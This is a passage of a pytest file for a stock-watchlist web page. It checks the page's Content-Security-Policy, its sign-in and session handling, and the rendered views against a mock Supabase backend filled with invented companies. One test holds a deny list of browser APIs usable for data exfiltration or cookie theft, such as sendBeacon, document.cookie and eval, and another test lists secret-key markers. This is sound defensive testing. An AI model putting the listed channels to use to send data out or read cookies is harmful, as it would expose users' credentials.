"""The Watchlist Desk page: how it is built, what it is allowed to do, and how it behaves in a real browser.

The first half needs no browser: the builder, the Content-Security-Policy and the rules for the page's script, checked on this page
and on the main dashboard side by side. The second half drives the page in Chrome against a stand-in for the Supabase project
(tests/wl_backend.py). Every company, price and filing there is invented. The browser tests are skipped, not failed, on a machine
without a browser."""
from __future__ import annotations

import base64
import csv
import hashlib
import io
import re
import shutil
import time
from datetime import datetime
from pathlib import Path

import pytest

import wl_backend as wb
from radar import watchlist_site as ws
from radar import watchlist_topics as wt
from radar.run import IST
from radar.site import build_site
from test_watchlist_topics import ANNOUNCEMENTS, HEADLINES

ENV = {"SUPABASE_URL": wb.URL, "SUPABASE_PUBLISHABLE_KEY": wb.PUBLISHABLE}
TEMPLATE_JS = Path(ws.SCRIPT)


def built(tmp_path, env=None) -> str:
    out = tmp_path / "watchlist.html"
    assert ws.build_watchlist_site(env or ENV, str(out))
    return out.read_text(encoding="utf-8")


def script_of(html: str) -> str:
    return re.search(r"<script>(.*?)</script>", html, re.S).group(1)


def csp_of(html: str) -> dict[str, str]:
    content = re.search(r'http-equiv="Content-Security-Policy" content="([^"]+)"', html).group(1)
    return {d.split(" ", 1)[0]: (d.split(" ", 1) + [""])[1] for d in content.split("; ")}


def index_html(tmp_path) -> str:
    out = tmp_path / "index.html"
    build_site({"seen": {}}, str(out), datetime(2026, 11, 26, 12, 0, tzinfo=IST))
    return out.read_text(encoding="utf-8")


# ============================================================================================================ builder ===

def test_nothing_is_built_or_written_until_supabase_url_is_set(tmp_path):
    out = tmp_path / "watchlist.html"
    assert ws.build_watchlist_site({}, str(out)) is False
    assert ws.build_watchlist_site({"SUPABASE_URL": "", "SUPABASE_PUBLISHABLE_KEY": wb.PUBLISHABLE}, str(out)) is False
    assert not out.exists()
    assert ws.configured({}) is False and ws.configured(ENV) is True


@pytest.mark.parametrize("env, needle", [
    ({"SUPABASE_URL": "https://example.com", "SUPABASE_PUBLISHABLE_KEY": wb.PUBLISHABLE}, "SUPABASE_URL"),
    ({"SUPABASE_URL": "http://abcdefghijkl.supabase.co", "SUPABASE_PUBLISHABLE_KEY": wb.PUBLISHABLE}, "SUPABASE_URL"),
    ({"SUPABASE_URL": wb.URL}, "SUPABASE_PUBLISHABLE_KEY is not set"),
    ({"SUPABASE_URL": wb.URL, "SUPABASE_PUBLISHABLE_KEY": "sb_secret_SECRETSECRETSECRETSECRET"}, "not a secret"),
    ({"SUPABASE_URL": wb.URL, "SUPABASE_PUBLISHABLE_KEY": "eyJhbGciOiJIUzI1NiJ9.legacy.service_role_key"}, "not a secret or legacy"),
    ({"SUPABASE_URL": wb.URL, "SUPABASE_PUBLISHABLE_KEY": "sb_publishable_short"}, "not a publishable key"),
])
def test_a_wrong_setting_stops_the_build_and_never_repeats_the_value(tmp_path, env, needle):
    with pytest.raises(ws.WatchlistSiteError) as e:
        ws.build_watchlist_site(env, str(tmp_path / "w.html"))
    assert needle.lower() in str(e.value).lower() or "must be the publishable" in str(e.value)
    for value in env.values():
        if len(value) > 16:
            assert value not in str(e.value)
    assert not (tmp_path / "w.html").exists() and ws.configured(env) is False


def test_the_build_is_byte_stable_and_leaves_no_placeholders(tmp_path):
    a = built(tmp_path)
    b = built(tmp_path)
    assert a == b
    for token in ws.PLACEHOLDERS:
        assert token not in a


def test_the_output_path_can_be_set_with_an_environment_variable(tmp_path):
    target = tmp_path / "deep" / "w.html"
    assert ws.build_watchlist_site({**ENV, "RADAR_WATCHLIST_SITE": str(target)})
    assert target.exists()


def test_a_run_builds_the_page_only_when_configured_and_never_fails_the_run(tmp_path, monkeypatch):
    from radar import run
    monkeypatch.setattr(run, "build_watchlist_site", lambda: (_ for _ in ()).throw(RuntimeError("boom")))
    src = Path(run.__file__).read_text()
    assert "build_watchlist_site()" in src and "except Exception" in src.split("build_watchlist_site()")[1][:600]


# ================================================================================ security, on both pages side by side ===

@pytest.fixture(params=["index", "watchlist"])
def page_html(request, tmp_path):
    return request.param, (index_html(tmp_path) if request.param == "index" else built(tmp_path))


def test_each_page_forbids_everything_it_does_not_need(page_html):
    name, html = page_html
    csp = csp_of(html)
    assert csp["default-src"] == "'none'" and csp["form-action"] == "'none'" and csp["base-uri"] == "'none'"
    assert csp["img-src"] == "'self' data:" and csp["font-src"] == "'self'" and csp["style-src"] == "'unsafe-inline'"
    assert csp["connect-src"] == ("'self'" if name == "index" else f"'self' {wb.URL}")
    assert re.fullmatch(r"'sha256-[A-Za-z0-9+/=]{44}'", csp["script-src"]), "scripts are allowed by one hash, nothing else"
    for d, v in csp.items():
        assert "*" not in v and "unsafe-eval" not in v and "http:" not in v, d
        if d == "script-src":
            assert "unsafe-inline" not in v
    code = script_of(html)
    digest = "sha256-" + base64.b64encode(hashlib.sha256(code.encode()).digest()).decode()
    assert csp["script-src"] == f"'{digest}'"
    assert len(re.findall(r"<script>", html)) == 1, "the one executable script; the data block is type=application/json"
    assert '<meta name="referrer" content="no-referrer">' in html and 'name="robots" content="noindex' in html


def test_each_page_has_no_inline_handlers_embeds_or_outside_links_in_its_markup(page_html):
    _, html = page_html
    head = html.partition("<script")[0] + html.rpartition("</script>")[2]
    markup = re.sub(r"<style>.*?</style>", "", html, flags=re.S)
    markup = re.sub(r"<script.*?</script>", "", markup, flags=re.S)
    assert not re.search(r"\son[a-z]+\s*=", markup), "no inline event attributes"
    assert not re.search(r"<(iframe|object|embed|base|applet)\b", markup, re.I)
    assert not re.search(r"<form\b[^>]*\b(action|method)\s*=", markup, re.I), "a form never submits anywhere; the page handles it"
    assert re.findall(r"<link[^>]*>", markup) == ['<link rel="icon" type="image/png" href="assets/favicon.png">']
    assert not re.search(r"(src|href|action)=\"(https?:)?//", markup, re.I), "nothing in the markup points off the site"
    assert "javascript:" not in markup.lower()
    assert head


def test_the_watchlist_script_may_ask_one_place_for_data_and_uses_no_risky_apis(tmp_path):
    code = script_of(built(tmp_path))
    for banned in ("innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "eval(", "new Function", "XMLHttpRequest", "WebSocket",
                   "sendBeacon", "import(", "document.cookie", "postMessage", "window.open", "location.assign", "location.href",
                   "EventSource", "importScripts", "createContextualFragment", "DOMParser", "srcdoc", "<iframe"):
        assert banned not in code, banned
    assert not re.search(r"set(Timeout|Interval)\(\s*[\"'`]", code), "timers take functions, never strings"
    assert re.findall(r"\bfetch\(", code) == ["fetch("], "one door to the network"
    assert "fetch(CFG.url + path" in code and not re.search(r"fetch\(\s*[\"'`]", code)
    assert "credentials: \"omit\"" in code and "referrerPolicy: \"no-referrer\"" in code and "cache: \"no-store\"" in code
    keys = sorted(set(re.findall(r"localStorage\.\w+\((\w+)", code)))
    assert keys == ["PREFS_KEY", "SESSION_KEY"]
    assert sorted(set(re.findall(r"sessionStorage\.\w+\((\w+)", code))) == ["SESSION_KEY"], "the tab's own storage holds only the sign-in, shared with the main page"
    assert 'SESSION_KEY = "nuvont.wl.session"' in code and 'PREFS_KEY = "nuvont.wl.prefs"' in code
    assert "textContent" in code and "createTextNode" in code


def test_the_page_carries_the_publishable_key_once_and_never_a_secret(tmp_path):
    html = built(tmp_path)
    assert html.count(wb.PUBLISHABLE) == 1 and html.count(wb.URL) == 2, "the key once, the address in the config and in the policy"
    for forbidden in ("sb_secret_", "service_role", "SUPABASE_SECRET", "eyJ", "GEMINI", "Bearer sb_"):
        assert forbidden not in html, forbidden
    code = script_of(html)
    assert 'apikey: CFG.key' in code and 'headers.Authorization = "Bearer " + S.token' in code
    assert "CFG.key" in code and code.count("CFG.key") == 1, "the publishable key goes in one header, nowhere else"
    assert "Authorization" in code and "Bearer \" + CFG.key" not in code


def test_the_page_only_writes_the_columns_the_database_lets_a_member_write():
    """The grants in the SQL file are the contract. A member may insert four columns and update two; user_id is filled
    in by the database (default auth.uid()) and checked by the row rule, so the page must never send it."""
    sql = (Path(__file__).resolve().parent.parent / "sql" / "watchlist_schema.sql").read_text(encoding="utf-8")
    ins = re.search(r"grant insert \(([^)]+)\) on public\.watchlist_items to authenticated", sql).group(1)
    upd = re.search(r"grant update \(([^)]+)\) on public\.watchlist_items to authenticated", sql).group(1)
    ins, upd = {c.strip() for c in ins.split(",")}, {c.strip() for c in upd.split(",")}
    code = TEMPLATE_JS.read_text(encoding="utf-8")
    for m in re.finditer(r'call\("(POST|PATCH)", "/rest/v1/watchlist_items"[^;]*?\{ body: \{([^}]*)\}', code):
        parts, depth, cur = [], 0, ""
        for ch in m.group(2):
            depth += ch in "([" ; depth -= ch in ")]"
            if ch == "," and depth == 0:
                parts.append(cur); cur = ""
            else:
                cur += ch
        keys = {k.strip().split(":")[0].strip() for k in parts + [cur] if k.strip()}
        allowed = ins if m.group(1) == "POST" else upd
        assert keys <= allowed, (m.group(1), sorted(keys - allowed))
    assert "user_id:" not in re.search(r'call\("POST", "/rest/v1/watchlist_items".*', code).group(0)


def test_every_address_in_the_page_is_the_project_or_an_exchange_or_screener_link(tmp_path):
    html = built(tmp_path)
    hosts = set(re.findall(r"https?://([a-z0-9.\-]+)", html))
    assert hosts <= {"abcdefghijkl.supabase.co", "www.bseindia.com", "www.nseindia.com", "www.w3.org", "nsearchives.nseindia.in", "screener.in"} | {h for h in hosts if h.endswith("nseindia.com")}, hosts


def test_the_page_never_speaks_in_lakhs_or_thousands_and_shows_market_cap_in_crores(tmp_path):
    html = built(tmp_path)
    text = re.sub(r"<style>.*?</style>", "", html, flags=re.S).lower()
    assert "lakh" not in text and "thousand" not in text
    assert '" Cr"' in script_of(html) and "market_cap_cr" in script_of(html)


def test_the_page_uses_the_same_brand_tokens_fonts_and_scale_as_the_dashboard(tmp_path):
    mine, theirs = built(tmp_path), index_html(tmp_path)
    for token in ("--brand:#063631", "--brand-2:#044f48", "--g3:#427872", "--g4:#64908b", "--t-xs:11.5px", "--t-sm:13px", "--t-md:15px", "--t-lg:21px",
                  "--t-xl:30px", "--t-2xl:44px", "--neg:#b3382c", "--line:#e2dacd"):
        assert token in mine, token
    assert "#f4eee6" in mine.lower() and "#f4eee6" in theirs.lower()
    fonts = lambda h: sorted(re.findall(r"@font-face\{[^}]+\}", h))
    assert fonts(mine) == fonts(theirs), "the same five font files, loaded from the same place"
    assert "Instrument Serif" in mine and "IBM Plex Sans" in mine and "Nuvont Rupee" in mine
    stack = lambda h, name: re.search(r"--" + name + r":([^;]*);", h).group(1)
    assert stack(mine, "sans") == stack(theirs, "sans") and stack(mine, "serif") == stack(theirs, "serif"), "the same font stacks, fallbacks included"
    css = re.sub(r"<script.*?</script>", "", mine, flags=re.S)
    assert not re.search(r"font-family:\s*(?!var\(--|\"(IBM Plex Sans|Instrument Serif|Nuvont Rupee)\")", css), "every font-family comes from the two tokens"


def test_the_watchlist_page_offers_the_same_five_sections_as_the_website(tmp_path):
    html = built(tmp_path)
    nav = re.search(r'<nav class="seg-nav" aria-label="Sections">(.*?)</nav>', html, re.S).group(1)
    nav = re.sub(r'<span class="l-s">.*?</span>', "", nav)   # the short names are for narrow screens only
    links = [(h, cur, re.sub(r"<[^>]+>", "", body)) for h, cur, body in re.findall(r'<a href="([^"]+)"( aria-current="page")?>(.*?)</a>', nav)]
    assert [(h, t) for h, _, t in links] == [("./#v=filings", "Filings"), ("./#v=desk", "IPO Desk"), ("./#v=research", "Research Desk"), ("./#v=sectors", "Sector Outlook"), ("watchlist.html", "Watchlist")]
    assert [t for _, cur, t in links if cur] == ["Watchlist"], "the current section is marked for assistive tech as well as by colour"
    assert 'href="./"' in html and "Back to the Nuvont Capital website" in html, "the logo and the sign-in card both lead home"
    assert "onclick" not in html.lower() and "javascript:" not in html.lower()


def index_build(tmp_path):
    out = tmp_path / "index.html"
    built = build_site({"seen": {}}, str(out), datetime(2026, 11, 26, 12, 0, tzinfo=IST))
    return out.read_text(encoding="utf-8"), built


def test_the_main_page_links_to_the_watchlist_only_when_the_watchlist_is_configured(tmp_path, monkeypatch):
    for k in ("SUPABASE_URL", "SUPABASE_PUBLISHABLE_KEY", "RADAR_REQUIRE_GATE"):
        monkeypatch.delenv(k, raising=False)
    off, built_off = index_build(tmp_path)
    assert '"watchlist":false' in off and built_off.mode == "open" and built_off.payload["watchlist"] is False
    monkeypatch.setenv("SUPABASE_URL", wb.URL)
    monkeypatch.setenv("SUPABASE_PUBLISHABLE_KEY", wb.PUBLISHABLE)
    on, built_on = index_build(tmp_path)
    # configured: the page is the gated one. It carries no data, so the flag travels in what the workers publish behind the sign-in
    assert built_on.mode == "gated" and built_on.payload["watchlist"] is True and '"watchlist"' not in on
    monkeypatch.setenv("SUPABASE_PUBLISHABLE_KEY", "not-a-key")
    broken, built_broken = index_build(tmp_path)
    assert built_broken.payload["watchlist"] is False, "a broken setting never advertises a page that was not built"
    assert built_broken.mode == "open" and wb.URL not in broken
    link = re.search(r'<a id="wl-link"[^>]*>.*?</a>', off, re.S).group(0)
    assert 'href="watchlist.html"' in link and " hidden" in link and link.endswith("</i>Watchlist</a>"), "hidden until the payload says the page exists"
    assert "<svg" not in link, "no padlock: the link is one more item of the same pill"
    pill = re.search(r'<nav class="seg-nav" aria-label="Sections">.*?</nav>', off, re.S).group(0)
    tabs = re.search(r'<div class="seg-tabs" role="tablist">.*?</div>', pill, re.S).group(0)
    assert 'id="wl-link"' in pill and "wl-link" not in tabs and "watchlist.html" not in tabs, "one pill holds the link, but a link is never one of the tabs"
    assert wb.URL not in off and wb.HOST not in off and wb.PUBLISHABLE not in off, "an open page never learns the project address or key"
    assert csp_of(off)["connect-src"] == "'self'"
    # the gated page is allowed to ask one more place, the team's own project, and nowhere else
    assert csp_of(on)["connect-src"] == f"'self' {wb.URL}"
    assert on.count(wb.PUBLISHABLE) == 1 and on.count(wb.URL) == 2


# ================================================================================================ real browser tests ===

@pytest.fixture(scope="module")
def chrome():
    sync_api = pytest.importorskip("playwright.sync_api")
    p = sync_api.sync_playwright().start()
    try:
        try:
            b = p.chromium.launch()
        except Exception:
            exe = shutil.which("google-chrome") or "/usr/bin/google-chrome"
            b = p.chromium.launch(executable_path=exe)
    except Exception:
        p.stop()
        pytest.skip("no browser is available on this machine")
    yield b
    b.close()
    p.stop()


@pytest.fixture(scope="module")
def origin(tmp_path_factory):
    server, url = wb.serve(wb.stage(tmp_path_factory.mktemp("wlsite")))
    yield url
    server.shutdown()


@pytest.fixture
def open_page(chrome, origin):
    made = []

    def make(user=wb.ANALYST, backend=None, viewport=(1440, 900), sign_in=True, keep=True, setup=None):
        be = backend or wb.Backend()
        ctx = chrome.new_context(viewport={"width": viewport[0], "height": viewport[1]}, accept_downloads=True)
        made.append(ctx)
        page = ctx.new_page()
        page.problems = []
        page.on("console", lambda m: page.problems.append(m.text) if m.type in ("error", "warning") and "Failed to load resource" not in m.text else None)
        page.on("pageerror", lambda e: page.problems.append("PAGEERROR " + str(e)))
        page.clock.set_fixed_time(wb.NOW)
        wb.attach(page, be, origin)
        if setup:
            setup(be)
        page.goto(origin + "/watchlist.html")
        if sign_in:
            login(page, user, keep)
        return page, be

    yield make
    for c in made:
        c.close()


def login(page, user=wb.ANALYST, keep=True):
    page.fill("#em", user["email"])
    page.fill("#pw", user["password"])
    if not keep:
        page.uncheck("#keep")
    page.click("#login-go")
    page.wait_for_selector("#app:not([hidden])")
    page.wait_for_selector("#rail-list .row-main, #rail-list .empty-rail")


def wait_until(page, expr, timeout=6000):
    """Polls a page expression. (Playwright's own wait_for_function evaluates a string, which the page's policy rightly forbids.)"""
    end = time.time() + timeout / 1000
    while time.time() < end:
        if page.evaluate(expr):
            return
        page.wait_for_timeout(50)
    raise AssertionError("timed out waiting for: " + expr)


def reqs(be, method, tail=""):
    return [r for r in be.log if r["method"] == method and r["path"].endswith(tail)]


def row(page, ticker):
    return page.locator("#rail-list li.row", has_text=ticker)


def rail_order(page, group_index=0):
    return page.eval_on_selector_all("#rail-list .row-main .lab b", "els => els.map(e => e.textContent)")


def toast(page):
    return page.locator("#toast").inner_text()


def search_and_pick(page, text, ticker):
    page.fill("#find", text)
    page.wait_for_selector(f'#find-res button[data-t="{ticker}"]')
    page.click(f'#find-res button[data-t="{ticker}"]')


# ----- signing in -----------------------------------------------------------------------------------------------------

def test_sign_in_sends_the_publishable_key_then_only_the_members_own_token(open_page):
    page, be = open_page()
    grant = [r for r in be.log if r["path"] == "/auth/v1/token"][0]
    assert grant["apikey"] == wb.PUBLISHABLE and grant["auth"] is None, "no token exists yet, so none is sent"
    assert grant["body"] == {"email": wb.ANALYST["email"], "password": wb.ANALYST["password"]}
    rest = [r for r in be.log if r["path"].startswith("/rest/v1/")]
    assert len(rest) >= 5
    for r in rest:
        assert r["apikey"] == wb.PUBLISHABLE
        assert r["auth"] and r["auth"].startswith("Bearer eyJfake.") and wb.PUBLISHABLE not in r["auth"], "the key is never the bearer"
    assert not any("sb_secret_" in str(r) for r in be.log)
    assert be.foreign == [] and page.problems == []


def test_a_wrong_password_says_so_and_stays_signed_out(open_page):
    page, be = open_page(sign_in=False)
    page.fill("#em", wb.ANALYST["email"]); page.fill("#pw", "not it"); page.click("#login-go")
    wait_until(page, "document.querySelector('#login-msg').textContent.length > 0")
    assert "don't match" in page.inner_text("#login-msg")
    assert page.is_hidden("#app") and page.evaluate("localStorage.getItem('nuvont.wl.session')") is None
    assert not [r for r in be.log if r["path"].startswith("/rest/")]


def test_both_fields_are_needed_and_there_is_no_sign_up_anywhere(open_page):
    page, be = open_page(sign_in=False)
    page.click("#login-go")
    assert "Enter your email and password" in page.inner_text("#login-msg")
    controls = page.eval_on_selector_all("a, button, label, input", "els => els.map(e => (e.textContent + ' ' + (e.placeholder || '') + ' ' + (e.type || '')).trim())")
    assert not [c for c in controls if re.search(r"sign.?up|register|create (an )?account|confirm password", c, re.I)], controls
    assert page.locator("input[type=password]").count() == 1
    assert be.signups == 0 and not [r for r in be.log if "signup" in r["path"]]


def test_the_session_survives_a_reload_by_trading_the_stored_refresh_token_for_a_new_one(open_page):
    page, be = open_page()
    before = page.evaluate("localStorage.getItem('nuvont.wl.session')")
    assert before.startswith("rt_"), "only the refresh token is kept, never the access token"
    page.reload()
    page.wait_for_selector("#app:not([hidden])")
    page.wait_for_selector("#rail-list .row-main")
    grant = [r for r in be.log if r["path"] == "/auth/v1/token" and r["query"].get("grant_type") == "refresh_token"][-1]
    assert grant["apikey"] == wb.PUBLISHABLE and grant["auth"] is None and grant["body"] == {"refresh_token": before}
    after = page.evaluate("localStorage.getItem('nuvont.wl.session')")
    assert after.startswith("rt_") and after != before, "refresh tokens rotate"
    assert page.is_hidden("#login")


def test_not_keeping_the_session_leaves_nothing_on_the_device_and_a_new_tab_asks_again(open_page, origin):
    page, be = open_page(keep=False)
    assert page.evaluate("Object.keys(localStorage)") == [], "nothing stays on the device"
    assert page.evaluate("Object.keys(sessionStorage)") == ["nuvont.wl.session"], "the tab alone holds the sign-in, so the main page in this tab shares it"
    page.reload()
    page.wait_for_selector("#app:not([hidden])")                   # the same tab: still this sign-in (single sign-on between the two pages)
    fresh = page.context.new_page()
    fresh.goto(origin + "/watchlist.html")
    fresh.wait_for_selector("#login:not([hidden])")                # another tab starts with no sign-in, and closing the tab ends this one
    assert fresh.is_hidden("#app") and fresh.evaluate("Object.keys(sessionStorage)") == []


def test_only_two_storage_keys_are_ever_used_and_no_cookies(open_page):
    page, _ = open_page()
    page.select_option(".tools select", "az")
    page.click("#rail-list .gh .tog >> nth=0")
    assert sorted(page.evaluate("Object.keys(localStorage)")) == ["nuvont.wl.prefs", "nuvont.wl.session"]
    assert page.evaluate("document.cookie") == "" and page.evaluate("sessionStorage.length") == 0
    assert "access_token" not in page.evaluate("JSON.stringify(localStorage)")


def test_signing_out_ends_the_session_everywhere_on_this_device(open_page):
    page, be = open_page()
    page.click("#signout")
    page.wait_for_selector("#login:not([hidden])")
    assert page.evaluate("localStorage.getItem('nuvont.wl.session')") is None
    out = reqs(be, "POST", "/auth/v1/logout")[0]
    assert out["query"] == {"scope": "local"} and out["auth"].startswith("Bearer eyJfake.")
    assert "signed out" in page.inner_text("#login-msg")
    assert page.inner_text("#rail-list") == "" or page.is_hidden("#app")


def test_an_ended_session_sends_the_member_back_to_sign_in_instead_of_failing_quietly(open_page):
    page, be = open_page()
    page.click("#rail-list li.row >> nth=0")
    page.wait_for_selector(".note-ta")
    be.tokens.clear(); be.refresh.clear()
    page.fill(".note-ta", "changed")
    page.click("text=Save note")
    page.wait_for_selector("#login:not([hidden])")
    assert "session ended" in page.inner_text("#login-msg").lower()
    assert page.evaluate("localStorage.getItem('nuvont.wl.session')") is None


# ----- reading: rail, overview, company view -----------------------------------------------------------------------------

def test_the_rail_groups_the_members_stocks_with_counts_prices_and_signed_moves(open_page):
    page, _ = open_page()
    heads = page.eval_on_selector_all("#rail-list .gh .tog", "els => els.map(e => e.textContent)")
    assert heads == ["Core4", "Order books3", "Turnarounds3"]
    forge = row(page, "DEMOFORGE").inner_text()
    assert "NSE" in forge and "1,284.55" in forge and "+1.78%" in forge
    assert "−1.01%" in row(page, "DEMOBANK").inner_text(), "a real minus sign, not a hyphen"
    assert "SME" in row(page, "DEMOPACK").inner_text() and "BSE" in row(page, "DEMOFAB").inner_text()
    assert row(page, "DEMOFAB").inner_text().count("—") == 2, "no price yet is shown as a dash, not a zero"
    assert row(page, "DEMOFORGE").locator(".dot.on").count() == 1 and row(page, "DEMOTEXT").locator(".dot.on").count() == 0
    assert "10 of 60 stocks" in page.inner_text(".rail-foot")
    assert page.problems == []


def test_the_overview_shows_the_digest_cards_and_money_in_crores(open_page):
    page, _ = open_page()
    assert "Desk Overview" in page.inner_text("#work h1")
    assert page.locator("#work .card").count() == 10
    chips = page.eval_on_selector_all(".chip", "els => els.map(e => e.textContent)")
    assert chips == ["All10", "With updates today2", "Filings2", "News2", "Block deals2"]
    forge = page.locator("#work .card", has_text="Demo Forge")
    text = forge.inner_text()
    assert "₹ 1,284.55" in text and "+1.78%" in text and "M-Cap ₹ 18,421 Cr" in text and "P/E 31.4" in text and "ROCE 22.8%" in text
    # the pill top right names the topic of the line at the bottom (it used to be the brief's own tag, which could disagree with it)
    assert forge.locator(".c-h .tag").inner_text() == "Orders and capex" and "Orders and capex" in forge.locator(".ai-src").inner_text()
    assert "Demo: Outcome of board meeting, order inflow update" in text, "under Important the card carries the newest important item"
    assert forge.locator("svg.spark polyline").count() == 1
    assert "No price yet" in page.locator("#work .card", has_text="Orient Fabrics").inner_text()
    assert "2 of 10 stocks have an important filing or headline in the last 24 hours" in page.inner_text(".digest")
    body = page.inner_text("body").lower()
    assert "lakh" not in body and "thousand" not in body


def test_digest_chips_filter_the_cards(open_page):
    page, _ = open_page()
    page.click(".chip:has-text('News')")
    assert page.locator("#work .card").count() == 2 and page.locator(".chip[aria-pressed=true]").inner_text().startswith("News")
    page.click(".chip:has-text('All')")
    assert page.locator("#work .card").count() == 10


def test_a_company_opens_with_price_range_fundamentals_brief_filings_and_news(open_page):
    page, be = open_page()
    row(page, "DEMOFORGE").locator(".row-main").click()
    page.wait_for_selector(".note-ta")
    wait_until(page, "document.querySelector('#work').innerText.includes('Loading') === false")
    w = page.inner_text("#work")
    assert "Demo Forge Industries Ltd" in w and "₹ 1,284.55" in w and "+₹22.45 (+1.78%)" in w and "~15 min delayed" in w
    links = {a.inner_text(): a.get_attribute("href") for a in page.locator(".co-sub a").all()}
    assert links == {"Screener": "https://www.screener.in/company/DEMOFORGE/consolidated/", "NSE": "https://www.nseindia.com/get-quotes/equity?symbol=DEMOFORGE"}
    assert page.locator("svg.chart polyline.line").count() == 1 and page.locator("svg.chart .area").count() == 1
    assert page.locator(".panel .track i").count() == 2 and page.locator(".co-day").count() == 0 and "₹ 1,246.95" in w and "₹ 1,299.96" in w and "₹ 796.42" in w
    assert "₹ 18,421 Cr" in w and "31.4" in w and "17.2%" in w and "22.8%" in w and "Fundamentals as of 30 Nov 2026" in w
    assert "Order Win" in w and "The board noted new orders of Rs 120 Cr in the quarter." in w
    cites = [a.get_attribute("href") for a in page.locator(".brief a.bc-src").all()]
    assert cites == ["https://www.bseindia.com/xml-data/corpfiling/AttachLive/demo-0001.pdf", "https://example.com/demo-forge-capacity",
                     "https://nsearchives.nseindia.in/corporate/demo-0002.pdf", "https://www.screener.in/company/DEMOFORGE/consolidated/"], "each card's footer links its sources"
    drawer = page.locator(".brief details.bc-drawer")
    assert drawer.locator("summary").inner_text() == "Sources (4)" and drawer.get_attribute("open") is None, "the numbered list is a drawer, closed until asked for"
    # one Catalysts feed replaces the separate BSE, NSE, News and block-deal lists; the brief stays above it
    assert page.locator(".feed").count() == 1 and page.locator(".sub-h").count() == 0 and page.locator(".blk-list").count() == 0
    titles = [h.inner_text() for h in page.locator("#work .panel h2").all()]
    assert titles.index("AI Market Brief") < titles.index("Catalysts") and "Exchange announcements" not in titles and "News" not in titles
    rows = cat_rows(page)
    assert rows[:3] == [["BSE filing", "Orders and capex", "Demo: Outcome of board meeting, order inflow update"],
                        ["News · Demo Business Wire", "Orders and capex", "Demo Forge adds capacity at its second plant"],
                        ["NSE filing", "Orders and capex", "Demo: Disclosure of order received"]], "newest first, each with its source and topic"
    assert [r[0] for r in rows[3:]] == ["Block deal"] * 3, "and the last week's block deals sit in the same list"
    pdfs = [a.get_attribute("href") for a in page.locator(".cat-feed a.pdf").all()]
    assert pdfs == ["https://www.bseindia.com/xml-data/corpfiling/AttachLive/demo-0001.pdf", "https://nsearchives.nseindia.in/corporate/demo-0002.pdf"]
    assert page.locator(".cat-feed a.ttl").get_attribute("href") == "https://example.com/demo-forge-capacity"
    assert page.locator("textarea.note-ta").input_value() == "Watching order book and capacity."
    # it asked for the company's own filings and news, newest first
    ann = [r for r in reqs(be, "GET", "/announcements") if r["query"].get("ticker") == "eq.DEMOFORGE"][0]
    assert ann["query"]["order"] == "published_at.desc,id.desc" and ann["query"]["limit"] == "40" and ann["query"]["offset"] == "0"
    nws = [r for r in reqs(be, "GET", "/news_items") if r["query"].get("ticker") == "eq.DEMOFORGE"][0]
    assert nws["query"]["order"] == "published_at.desc,id.desc" and nws["query"]["limit"] == "25" and nws["query"]["offset"] == "0"
    assert page.problems == []


def test_every_brief_bullet_shows_its_date_source_and_link(open_page):
    page, _ = open_page()
    open_company(page, "DEMOFORGE")
    assert page.inner_text(".brief .win") == "Reviewed over the last 90 days, 2 Sep 2026 to 1 Dec 2026."
    cards = page.locator(".brief .bc-card").evaluate_all(
        "lis => lis.map(li => [li.querySelector('.bc-pill').textContent, li.querySelector('.bc-date').textContent, [...li.querySelectorAll('.bc-foot .bc-src')].map(b => [b.textContent, b.href || ''])])")
    assert [c[1] for c in cards] == ["1 Dec 2026", "1 Dec 2026", "30 Nov 2026"], "the card's date is the newest of what it cites"
    assert [c[2] for c in cards] == [
        [["1 Dec 2026 · BSE filing", "https://www.bseindia.com/xml-data/corpfiling/AttachLive/demo-0001.pdf"]],
        [["1 Dec 2026 · Demo Business Wire", "https://example.com/demo-forge-capacity"], ["1 Dec 2026 · NSE filing", "https://nsearchives.nseindia.in/corporate/demo-0002.pdf"]],
        [["30 Nov 2026 · Price history", "https://www.screener.in/company/DEMOFORGE/consolidated/"]]]
    for a in page.locator(".bc-foot a").all():
        assert a.get_attribute("target") == "_blank" and "noopener" in a.get_attribute("rel") and "(opens in a new tab)" in a.get_attribute("aria-label")
    assert page.locator(".brief .src > div").count() == 4, "the numbered source list still shows what each citation is"
    assert "Amounts are in rupees crore" in page.inner_text(".ai-note")
    assert page.problems == []


def test_a_brief_from_before_the_tags_still_shows_a_date_and_source(open_page):
    page, _ = open_page()
    open_company(page, "DEMOAUTO")
    assert page.locator(".brief .bc-src").all_inner_texts() == ["1 Dec 2026 · Exchange filing"]
    assert page.locator(".brief a.bc-src").count() == 0, "no link was stored, so none is invented"
    assert page.locator(".brief .win").count() == 0, "an old brief does not claim a review period it never recorded"
    assert page.problems == []


def test_the_brief_says_what_period_it_covers_and_what_an_empty_one_means(open_page):
    def ipo(be):
        be.briefs[0]["sources_json"][-1] = {"k": "win", "d": "2026-11-10", "e": "2026-12-01", "ipo": True}
        be.briefs[2]["sources_json"] = [{"k": "win", "d": "2026-11-10", "e": "2026-12-01", "ipo": True}]
    page, _ = open_page(setup=ipo)
    open_company(page, "DEMOFORGE")
    assert page.inner_text(".brief .win") == "Reviewed from the listing day, 10 Nov 2026 to 1 Dec 2026, as it listed less than 90 days ago."
    open_company(page, "DEMOGREEN")
    assert page.inner_text(".brief") == "No filings or headlines since the listing on 10 Nov 2026, so there is nothing to summarise."
    page2, _ = open_page()
    open_company(page2, "DEMOGREEN")
    assert page2.inner_text(".brief") == "No filings or headlines in the last 3 months (since 2 Sep 2026), so there is nothing to summarise."
    assert page.problems == [] and page2.problems == []


def test_the_overview_card_carries_the_date_and_source_of_the_line_it_shows(open_page):
    page, _ = open_page()
    forge = page.locator("#work .card", has_text="Demo Forge")
    # under Important (the default) the line is the newest important filing or headline, with its date, topic and source
    assert forge.locator(".ai").inner_text() == "Demo: Outcome of board meeting, order inflow update"
    assert forge.locator(".ai-src").inner_text() == "1 Dec 2026 · Orders and capex · BSE filing"
    assert forge.locator("a").count() == 0, "a card is one button, so the source is text here and a link inside the stock"
    green = page.locator("#work .card", has_text="Demo Green Energy")
    assert "Nothing important in the last 3 days." in green.inner_text() and green.locator(".ai-src").count() == 0, "it has one headline stored, but not an important one"
    # under All it is the brief's first line, tagged by the bullet's own date and source (the brief came without its source list)
    page.click("#work .imp-sw button:has-text('All')")
    forge = page.locator("#work .card", has_text="Demo Forge")
    assert forge.locator(".ai").inner_text().startswith("The board noted new orders") and forge.locator(".ai-src").inner_text() == "1 Dec 2026 · BSE filing"
    assert page.problems == []


def test_a_card_whose_brief_has_no_tag_of_its_own_says_it_is_an_ai_summary_and_when(open_page):
